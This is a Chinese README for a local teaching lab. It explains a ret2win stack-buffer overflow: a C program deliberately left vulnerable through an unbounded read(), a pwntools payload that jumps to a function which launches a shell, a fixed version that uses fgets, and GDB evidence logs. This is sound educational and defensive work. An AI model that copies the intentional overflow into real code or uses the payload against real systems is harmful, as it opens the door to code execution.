# 栈溢出实验：ret2win（仅限本地教学）

> **仅限本地教学实验。** 本目录的 C 目标程序是**故意保留漏洞**的教学样本，flag 是本地占位符（`flag.txt`），不是真实秘密。利用脚本只启动本仓库自己编译的 `build/stack_overflow/vulnerable` 子进程，不连接任何远程主机。请勿把同样的代码/脚本用于未授权的真实系统。

## 1. 实验目标

1. 观察 `read()` 无界写入如何覆盖栈上的 saved RBP 与 saved RIP。
2. 用 pwntools 构造 `offset + ret + win` 的 ret2win payload，跳到 `win()`，由 `win()` 执行 `execl("/bin/sh", "sh", NULL)`，再在本地 shell 中读取本地 flag。
3. 对比修复版：`fgets(name, sizeof(name), stdin)` 限制读入长度，同一 payload 不能进入 `win()`。
4. 用 GDB 脚本留下“返回地址被覆盖”“栈帧布局”“saved RIP 偏移 72”的可复现证据。

## 2. 文件清单

| 路径 | 作用 |
| --- | --- |
| `src/stack_overflow/vulnerable.c` | 漏洞目标：`char name[64]`，`read(STDIN_FILENO, name, 256)`；保留 `win()` |
| `src/stack_overflow/fixed.c` | 修复目标：`fgets(name, sizeof(name), stdin)`；保留 `win()` 作对照但不可达；启用 PIE/Canary/FORTIFY |
| `experiments/stack_overflow/exploit.py` | 本地 ret2win 利用，成功返回 0 |
| `experiments/stack_overflow/check_fixed.py` | 负向验证：同一 payload 发给修复版，确认没有被劫持 |
| `experiments/stack_overflow/flag.txt` | 本地占位 flag：`FLAG{stack_overflow_lab_local_only}` |
| `experiments/stack_overflow/gdb/inspect_overflow.gdb` | GDB 证据：越界输入导致 saved RIP 被 `0x4242424242424242` 覆盖 |
| `experiments/stack_overflow/gdb/inspect_frame.gdb` | GDB 证据：`handle_input` 的 `&name`、`rbp`、`rbp - &name`、`rbp + 8 - &name` |
| `experiments/stack_overflow/gdb/overflow_input.bin` | 最小崩溃输入：`A*72 + B*8`（80 字节，无换行） |
| `experiments/stack_overflow/gdb/safe_input.txt` | 正常输入：`Alice` + 换行 |

构建产物位于 `build/stack_overflow/`（不在版本库中，由根 `Makefile` 生成）：

- `build/stack_overflow/vulnerable`：非 PIE、无 Canary、可执行栈、无 RELRO、FORTIFY 关闭。
- `build/stack_overflow/fixed`：PIE、Canary、Full RELRO、NX、FORTIFY 开启。

保护选项以根 `Makefile` 和实际 ELFScope 输出为准；2026-12-29 的 Linux 实测与 [04-elfscope-security.log](../../reports/evidence/linux/04-elfscope-security.log) 中的矩阵一致（见第 8 节）。

## 3. 构建与环境

要求：Linux x86-64（Ubuntu/WSL 等）、`gcc`、`make`、`gdb`、Python 3.9+ 以及 pwntools。

```bash
# 在仓库根目录执行
make all

# 仅构建本实验
make build/stack_overflow/vulnerable build/stack_overflow/fixed

# pwntools（推荐用项目虚拟环境；见 requirements.txt）
python3 -m pip install -r requirements.txt
```

2026-12-29 在 WSL2 Ubuntu 24.04.5（GCC 13.3.0）上实际执行 `make clean all`：构建成功；唯一的编译警告是 `vulnerable.c` 中 `read` 向 64 字节的 `name` 写入 256 字节的 `-Wstringop-overflow=` 警告，这是故意漏洞的预期结果（见 [01-build.log](../../reports/evidence/linux/01-build.log)）；`fixed` 构建无警告。

`exploit.py` / `check_fixed.py` 会在导入 pwntools 失败时打印上述安装提示并以非 0 退出。

## 4. 漏洞原理与栈布局

漏洞目标的关键代码：

```c
__attribute__((noinline)) void win(void) {
    puts("[+] WIN: reached win() - spawning local /bin/sh");
    execl("/bin/sh", "sh", (char *)NULL);
    perror("execl");
    _exit(1);
}

void handle_input(void) {
    char name[64];                 /* 64 字节缓冲区 */
    write(STDOUT_FILENO, "Enter your name: ", ...);
    if (read(STDIN_FILENO, name, 256) <= 0)   /* 故意无界写入 */
        return;
    printf("Hello, %s!\n", name);
}
```

编译参数使用 `-O0 -g -fno-omit-frame-pointer -fno-stack-protector -fno-pie` 等（见 `Makefile`），因此 `name` 紧挨着 saved RBP：

```text
高地址
+--------------------------+
| saved RIP (return addr)  |  <- rbp + 8   = name + 72 (0x48)
+--------------------------+
| saved RBP                |  <- rbp       = name + 64 (0x40)
+--------------------------+
| name[64]                 |  <- rbp - 0x40
+--------------------------+
低地址
```

- saved RIP 偏移 = `64 + 8 = 72`（默认值，`DEFAULT_OFFSET = 72`）。
- 溢出 payload 为 `b"A" * 72 + p64(ret) + p64(win)`，共 88 字节，小于 `read()` 的 256 字节上限。
- **为什么要多一个 `ret` gadget**：`handle_input` 用 `ret` 返回时，saved RIP 被换成 `win` 后，`win` 入口处的 `rsp` 对齐不是 SysV ABI 期望的 `8 (mod 16)`。多放一个 `ret` 会先弹掉一个 8 字节槽位，再进入 `win`，把栈对齐恢复到 `8 (mod 16)`；否则 `win` 调用的 glibc 函数（如 `puts`）可能因 `movaps` 对未对齐地址操作而崩溃。这是 ret2win 的常见坑，**不要通过“碰运气”删掉 ret 对齐来验证**。
- exploit 用 `send(payload)` 而不是 `sendline(payload)`：`read(0, ...)` 有数据就返回，不需要换行；多发的 `\n` 会留在 stdin 里被后面的 `/bin/sh` 当成空命令。`check_fixed.py` 面向 `fgets()`，所以会额外发送一个换行，但溢出字节本身与 exploit 完全一致（同一 offset、同一 `ret`/`win` 地址）。
- 仅 `open("/bin/sh")` 不是目标：`win()` 用 `execl("/bin/sh", "sh", NULL)` 启动本地 shell，exploit 在收到 marker 后向该 shell 发送 `echo PWNED_BY_RET2WIN; id; cat experiments/stack_overflow/flag.txt; exit`。

## 5. 运行 exploit

```bash
# 在仓库根目录（脚本也从任意目录调用均可，内部按 __file__ 定位仓库根）
python3 experiments/stack_overflow/exploit.py

# 不同 GCC/布局导致偏移变化时（用 GDB 重新确认后，把实测偏移替换为 N）
python3 experiments/stack_overflow/exploit.py --offset N

# 每一步接收的超时（默认 5 秒）
python3 experiments/stack_overflow/exploit.py --timeout 10
```

`--offset` 被限制在 `72..240`：小于 72 覆盖不到 saved RIP；`offset + 16 > 256` 会超过目标的 `read()` 长度。脚本不会自动暴力探测偏移，失败时会给出 GDB 复查命令。

### 实测输出（2026-12-29；[09-stack-exploit.log](../../reports/evidence/linux/09-stack-exploit.log) 摘录）

> 以下为 2026-12-29 在 WSL2 Ubuntu 24.04.5 上运行 `bash scripts/verify_linux.sh` 时 `09-stack-exploit` 步骤的真实输出（为便于阅读省略了 pwntools 的 `[x]` 调试行；完整日志见链接）。`ret`/`win` 地址来自这次 no-PIE 构建；PID、`uid`/`gid` 等来自这一次运行。其他运行中的 PID 和栈地址会随 ASLR 变化，文件路径前缀也取决于仓库位置；重新运行请以新日志为准。

```text
$ python3 experiments/stack_overflow/exploit.py
[*] target     : build/stack_overflow/vulnerable
[*] offset     : 72
[*] ret gadget : 0x40101a  (stack alignment before win())
[*] win()      : 0x401216
[*] payload    : 88 bytes = 72 filler + ret + win
[+] Starting local process '/mnt/d/develop/dsh/PROGRAM/Binary-Security-Lab/build/stack_overflow/vulnerable': pid 229
[+] WIN: reached win() - spawning local /bin/sh
[+] reached win() and received its marker; sending the local shell command

=== shell output (from the /bin/sh started by win()) ===

PWNED_BY_RET2WIN
uid=1000(yzm) gid=1000(yzm) groups=1000(yzm),4(adm),27(sudo)
FLAG{stack_overflow_lab_local_only}
=== end of shell output ===
[+] SUCCESS: ret2win redirected control to win() at 0x401216, the local shell ran the command, and the lab flag was verified.
[+] FLAG: FLAG{stack_overflow_lab_local_only}
[*] Process '/mnt/d/develop/dsh/PROGRAM/Binary-Security-Lab/build/stack_overflow/vulnerable' stopped with exit code 0 (pid 229)
```

成功判定：stdout 含 `PWNED_BY_RET2WIN` 与 `FLAG{stack_overflow_lab_local_only}`，脚本退出码 0；脚本会把收到的 `win()` 标记行 `[+] WIN: reached win() - spawning local /bin/sh` 原样回显到 stdout（`Hello, <binary payload>!` 那行含 override 地址的原始字节，不回显）。2026-12-29 的 `09-stack-exploit` 步骤实际得到上述输出并通过（[09 日志](../../reports/evidence/linux/09-stack-exploit.log)）；`scripts/verify_linux.sh` 检查 `PWNED_BY_RET2WIN` 与 flag。`uid=1000(yzm)`、PID 和完整路径属于这一次运行，其他环境/运行会不同。

### 失败时如何诊断

`exploit.py` 在以下情况返回 1 并打印目标退出码、最后输出和建议的 GDB 命令：

- 目标没有打印 `Enter your name: ` 提示；
- 没有收到 `[+] WIN: reached win() - spawning local /bin/sh`（常见原因：offset 不对、栈对齐不正确导致 `win` 内部崩溃、二进制不是预期的 Linux 构建）；
- 已到 `win()` 但 shell 没有输出 flag（检查 `/bin/sh` 是否存在、相对路径 `experiments/stack_overflow/flag.txt` 是否可读）。

推荐排查顺序：

```bash
# 1) 确认偏移：看 rbp - &name 与 rbp + 8 - &name
gdb -q -batch -x experiments/stack_overflow/gdb/inspect_frame.gdb \
  --args build/stack_overflow/vulnerable

# 2) 确认返回地址真的被覆盖
gdb -q -batch -x experiments/stack_overflow/gdb/inspect_overflow.gdb \
  --args build/stack_overflow/vulnerable

# 3) 用新偏移重试
python3 experiments/stack_overflow/exploit.py --offset <rbp + 8 - &name>
```

**实测确认（2026-12-29）**：在 [13-gdb-stack-overflow.log](../../reports/evidence/linux/13-gdb-stack-overflow.log) 中，崩溃时 GDB 显示 `$rip = 0x4012b2`（`handle_input+93` 的 `ret` 指令），而 saved-RIP 栈槽（`0x7fffffffe558`）与 `bt` 的 #1 帧均为 `0x4242424242424242`。x86-64 上 `ret` 把非规范地址装入 RIP 会产生 #GP，所以故障指令就是 `ret`、`$rip` 指向 `ret` 是正常的。因此 `inspect_overflow.gdb` 在进入 `handle_input` 的原始入口时记录 `$rsp` 作为 saved-RIP 槽位，并在崩溃后检查该槽位的值（以及 `bt`），而不是只检查崩溃时的 `$rip`。Windows PE 干跑（补充证据，不是 Linux）也观察到同一现象。

## 6. `check_fixed.py`：修复版负向验证

```bash
python3 experiments/stack_overflow/check_fixed.py
python3 experiments/stack_overflow/check_fixed.py --offset 72 --timeout 5
```

它做什么：

1. 与 `exploit.py` 一样，从 `build/stack_overflow/vulnerable` 的 ELF 里取 `win` 和 `ret` gadget，构造同一份 88 字节 overflow payload（`offset=72` 时）。
2. 用标准库 `subprocess` 启动 `build/stack_overflow/fixed`，写入 `payload + b"\n"`（修复版用 `fgets`，换行让它及时返回）。
3. 用 `communicate(timeout=...)` 限时等待；**超时会 `kill()` 子进程并判失败**，不会挂起。
4. 要求：退出码为 0；输出中没有 `[+] WIN: reached win() - spawning local /bin/sh`、`PWNED_BY_RET2WIN`、flag；输出含 `Hello,`（证明修复版确实处理了输入）；若输出了 `(name length: N bytes)`，则要求 `N <= 63`。
5. 全部满足时打印 `[+] PASS: ...` 并返回 0。**成功路径不打印任何获胜标记。**

为什么仍要读取 `build/stack_overflow/vulnerable`：因为“同一 payload”必须使用同一组 `ret`/`win` 地址；只读取修复版的地址没有意义（修复版是 PIE + Canary，地址也不同）。修复版实际执行 `fgets(name, sizeof(name), stdin)`，最多读 63 个字节，溢出根本不会发生。

**这个检查的边界（负对照）**：payload 里的 `ret`/`win` 是 `vulnerable` 的非 PIE 地址；`fixed` 是 PIE + Canary + FORTIFY，这些绝对地址并不对应修复版的映射布局。因此 `check_fixed.py` 证明的是“同一份 overflow 输入下，修复版仍走 `fgets` 路径、正常退出、没有获胜输出”，而不是“修复版对所有可能的、针对它自己计算的 payload 都不可利用”的完整证明。修复版真正阻止溢出的是有限的 `fgets` 读入（以及 PIE/Canary/FORTIFY 纵深防御），这由源码、构建 flags 和 ELFScope 的保护输出共同说明。

### 实测输出（2026-12-29；[10-stack-fixed-check.log](../../reports/evidence/linux/10-stack-fixed-check.log) 摘录）

```text
$ python3 experiments/stack_overflow/check_fixed.py
[*] fixed-target negative control
[*] fixed target : build/stack_overflow/fixed
[*] payload      : 88 bytes, same bytes as exploit.py (offset=72, ret=0x40101a, win=0x401216) + '\n'
[*] timeout      : 5.0s
[*] fixed target reported name length = 63 bytes (the 72-byte filler was truncated by fgets).
[*] target output:
Enter your name: Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA! (name length: 63 bytes)
[*] exit code: 0
[+] PASS: the fixed target exited normally and did not execute the overflow or spawn a shell.
```

2026-12-29 的 `10-stack-fixed-check` 步骤实际得到上述结果并通过（退出码 0，目标退出码 0，`name length = 63 bytes`）；日志中不含 `PWNED_BY_RET2WIN` 或 flag。[10 日志](../../reports/evidence/linux/10-stack-fixed-check.log)

## 7. GDB 证据

全部命令从**仓库根目录**执行（GDB 脚本里的 `run < experiments/...` 使用相对于当前目录的路径）。脚本不依赖硬编码的源码行号：断点是函数符号或原始入口地址。

```bash
mkdir -p reports/evidence/linux

# 栈溢出：越界输入 → saved RIP 被覆盖
gdb -q -batch -x experiments/stack_overflow/gdb/inspect_overflow.gdb \
  --args build/stack_overflow/vulnerable \
  > reports/evidence/linux/13-gdb-stack-overflow.log 2>&1

# 栈帧：正常输入在 printf 处停住，查看 &name、rbp、距离、栈内容
gdb -q -batch -x experiments/stack_overflow/gdb/inspect_frame.gdb \
  --args build/stack_overflow/vulnerable \
  > reports/evidence/linux/14-gdb-stack-frame.log 2>&1
```

`scripts/verify_linux.sh` 已按上述方式执行这两个脚本（步骤 13、14），并检查日志里的 sentinel。

### 7.1 `inspect_overflow.gdb`

- 输入：`overflow_input.bin` = `A*72 + B*8`。
- 过程：反汇编 `handle_input`；`break *handle_input`（原始入口）后 `run < .../overflow_input.bin`；记录 `$rsp` 为 saved-RIP 槽位；`continue` 到崩溃；打印寄存器、`bt`、被覆盖栈。
- 实测观察（2026-12-29；[13-gdb-stack-overflow.log](../../reports/evidence/linux/13-gdb-stack-overflow.log)）：
  - 崩溃信号为 `SIGSEGV`，`$rip = 0x4012b2`（`handle_input+93` 的 `ret` 指令）；
  - `bt` 的 #1 帧为 `0x4242424242424242`；
  - `saved-RIP slot [0x7fffffffe558] = 0x4242424242424242`；
  - 栈上有 64 字节 `A`、8 字节 `A` 的 saved RBP、8 字节 `B` 的 saved RIP（`0x7fffffffe510` 起 0x40 字节 `A`，随后 8 字节 `A`，再是 8 字节 `B`）；
  - 最后输出 sentinel：`=== GDB_EVIDENCE_OK: stack_overflow ===`。
- 如果 saved-RIP 槽位不是 `0x4242424242424242`，脚本打印 `=== GDB_EVIDENCE_FAIL: ... ===` 并以非 0 退出（`quit 1`）。这通常意味着 offset 约定变了，需要同步更新 `overflow_input.bin`、exploit 默认值和 README。`13` 步骤本次 PASS；栈槽地址 `0x7fffffffe558` 来自这一次运行，ASLR 会使其他运行不同。

### 7.2 `inspect_frame.gdb`

- 输入：`safe_input.txt` = `Alice\n`。
- 过程：`break handle_input` 后运行；再 `break printf` 并 `continue`；`bt` 后 `up` 回到 `handle_input` 帧；打印 `rbp`、`&name`、`rbp - &name`、`rbp + 8 - &name`、`x/12gx $rbp-0x40`、`x/16bx &name`、`x/s &name`。
- 实测观察（2026-12-29；[14-gdb-stack-frame.log](../../reports/evidence/linux/14-gdb-stack-frame.log)）：
  - 停在 `handle_input` 的 `printf` 调用（`__printf (format=0x40205b "Hello, %s!\n")`）后，`up` 回到 `handle_input` 帧；
  - `rbp = 0x7fffffffe550`，`&name = 0x7fffffffe510`；
  - `rbp - &name == 0x40`；
  - `rbp + 8 - &name == 0x48`（十进制 72，即 saved RIP 偏移）；
  - 栈内容从 `name` 到 saved RBP、saved RIP 连续可见；本次 `x/s &name` 输出 `"Alice\n"`；
  - 最后输出 sentinel：`=== GDB_EVIDENCE_OK: stack_frame ===`。
- 脚本仅在 `rbp - &name == 0x40` 时打印 sentinel，否则 `quit 1`。`14` 步骤本次 PASS；上述栈地址来自这一次运行，ASLR 会使其他运行不同。

`x/s &name` 在其他输入/运行中可能打印 `Alice` 后跟着未初始化栈字节，这是无 NUL 结尾的 `read()` 输入的正常现象，不代表脚本出错；本次日志中 `"Alice\n"` 后恰好遇到 NUL，因此只显示到换行。

## 8. 验证状态（诚实记录）

- **Linux 实测（2026-12-29，WSL2 Ubuntu 24.04.5）**：实际运行 `bash scripts/verify_linux.sh`，结果为 **`RESULT: PASS (26 checks passed, 0 failed)`**；[summary.txt](../../reports/evidence/linux/summary.txt) 记录 `passed: 26`、`failed: 0`。环境为 Ubuntu 24.04.5 LTS、内核 6.18.58.1-microsoft-standard-WSL2、GCC 13.3.0、glibc 2.39、GDB 15.1（加载 pwndbg）、pwntools 4.15.1、ASLR=2（[00-environment.log](../../reports/evidence/linux/00-environment.log)）。与本实验相关的实测：
  - `make clean all` 成功；`vulnerable.c` 中 `read` 溢出到 64 字节 `name` 的 `-Wstringop-overflow=` 警告是预期/设计行为，`fixed` 无警告（[01-build.log](../../reports/evidence/linux/01-build.log)）。ELFScope 保护矩阵与设计一致：vulnerable = PIE disabled / NX disabled / Canary disabled / RELRO none / FORTIFY disabled / stripped no；fixed = enabled / enabled / enabled / full / enabled / no（[04-elfscope-security.log](../../reports/evidence/linux/04-elfscope-security.log)）。
  - 栈 exploit：offset 72、ret `0x40101a`、win `0x401216`、payload 88 字节；输出 WIN marker、`PWNED_BY_RET2WIN`、`uid=1000(yzm)`、`FLAG{stack_overflow_lab_local_only}`，目标退出码 0、exploit 脚本退出码 0（[09-stack-exploit.log](../../reports/evidence/linux/09-stack-exploit.log)）。
  - 修复版负向检查：同一 payload 下 `name length = 63 bytes`（`fgets` 截断），无 marker/PWNED/flag，目标退出码 0、脚本 PASS（[10-stack-fixed-check.log](../../reports/evidence/linux/10-stack-fixed-check.log)）。负向检查的边界见第 6 节：它只证明这份给定 payload 未成功，不是对所有可能 payload 的完整证明。
  - GDB：`inspect_overflow.gdb` 与 `inspect_frame.gdb` 的 sentinel 均 PASS；崩溃时 `$rip = 0x4012b2`（`ret`），saved-RIP 槽与 `bt` #1 为 `0x4242424242424242`；`rbp - &name = 0x40`、`rbp + 8 - &name = 0x48`（[13-gdb-stack-overflow.log](../../reports/evidence/linux/13-gdb-stack-overflow.log)、[14-gdb-stack-frame.log](../../reports/evidence/linux/14-gdb-stack-frame.log)）。
  - 以上地址/PID/`uid` 是这一次运行的观测；ASLR 会让 PID、栈地址等变化，`ret`/`win` 地址由这次 no-PIE 构建决定。重跑请以新日志为准。
- **补充（非 Linux）：Windows PE 干跑与 C 语法检查**：在 Windows 开发机上用 TDM-GCC 9.2.0 对 C 文件按等价 flags 做 `-fsyntax-only`（退出码 0；证据 [windows-c-syntax-check.txt](../../reports/evidence/windows-c-syntax-check.txt)），并编译 Windows PE 烟雾目标后运行两个 GDB 脚本，均输出 OK sentinel（退出码 0）；另用临时 `quit 1` 脚本确认 GDB 失败退出码为 1，但没有单独触发两个脚本的 FAIL 分支。这些只是 Windows PE 上的语法/命令/断点烟雾测试，**不是 Linux ELF 或 ABI 验证**，不能替代上面的 Linux 结果；汇总见 [windows-gdb-pe-dryrun.txt](../../reports/evidence/windows-gdb-pe-dryrun.txt)。
- **剩余边界**：Windows PE 干跑只覆盖 GDB 命令与控制流；`check_fixed.py` 是给定 payload 的负向检查；GDB 脚本的 FAIL 分支没有被专门触发测试；`ret` 对齐的解释依赖 x86-64 SysV ABI。Linux 实测以本次 26 项 PASS 的日志为准；重新运行可能因 ASLR、编译器或环境不同而需要重新核对。

## 9. 故障排查

| 现象 | 排查 |
| --- | --- |
| `exploit.py` 收不到 marker | 先跑 `inspect_frame.gdb` 确认 `rbp + 8 - &name`；确认 `win` 的地址与 ret gadget 来自同一个 `vulnerable` ELF；确认没有删掉 `ret` gadget（对齐问题会让 `win` 内部崩溃） |
| 收到 marker，但 shell 无输出/无 flag | 检查 `/bin/sh`（Ubuntu 上通常是 dash）；确认当前目录是仓库根（exploit 用 `cwd=ROOT`，shell 的 `cat experiments/...` 相对仓库根）；检查 `flag.txt` 是否存在且可读 |
| `pwn` 导入失败 | `python3 -m pip install -r requirements.txt`，或 `python3 -m pip install 'pwntools>=4.12,<5.0'` |
| `check_fixed.py` 报 payload 长度/offset | `--offset` 只能是 `72..240`；与 exploit 使用同一个值 |
| `check_fixed.py` 超时 | 默认 5 秒，正常修复版应立即退出；若环境较慢可加 `--timeout 10`；超时会 kill 并判失败 |
| `make` 报 `execstack`/`norelro` 不支持 | 仅 Linux GNU ld 需要；本实验必须在 Linux 构建。Windows 上无法验证这些链接选项 |
| GDB 提示 `No symbol table` / 断点落在错误位置 | 确认用 `make all` 生成带 `-g` 的 `vulnerable`；不要 strip；按 README 从仓库根运行 |

## 10. 与 `scripts/verify_linux.sh` 的对应关系

| verify 步骤 | 证据 | 结果 |
| --- | --- | --- |
| `09-stack-exploit` | [09-stack-exploit.log](../../reports/evidence/linux/09-stack-exploit.log) | PASS：`PWNED_BY_RET2WIN`、`uid=1000(yzm)`、flag、目标退出码 0 |
| `10-stack-fixed-check` | [10-stack-fixed-check.log](../../reports/evidence/linux/10-stack-fixed-check.log) | PASS：目标退出码 0，`name length = 63 bytes`，日志不含 `PWNED_BY_RET2WIN` |
| `13-gdb-stack-overflow` | [13-gdb-stack-overflow.log](../../reports/evidence/linux/13-gdb-stack-overflow.log) | PASS：sentinel `GDB_EVIDENCE_OK: stack_overflow` |
| `14-gdb-stack-frame` | [14-gdb-stack-frame.log](../../reports/evidence/linux/14-gdb-stack-frame.log) | PASS：sentinel `GDB_EVIDENCE_OK: stack_frame` |

以上结果来自 2026-12-29 的 Linux 实测，汇总见 [summary.txt](../../reports/evidence/linux/summary.txt)（`passed: 26`、`failed: 0`）。本文档中的地址只代表这一次运行；重跑后请以新日志核对并更新相关数值，不要把示例或历史地址当成固定常量。
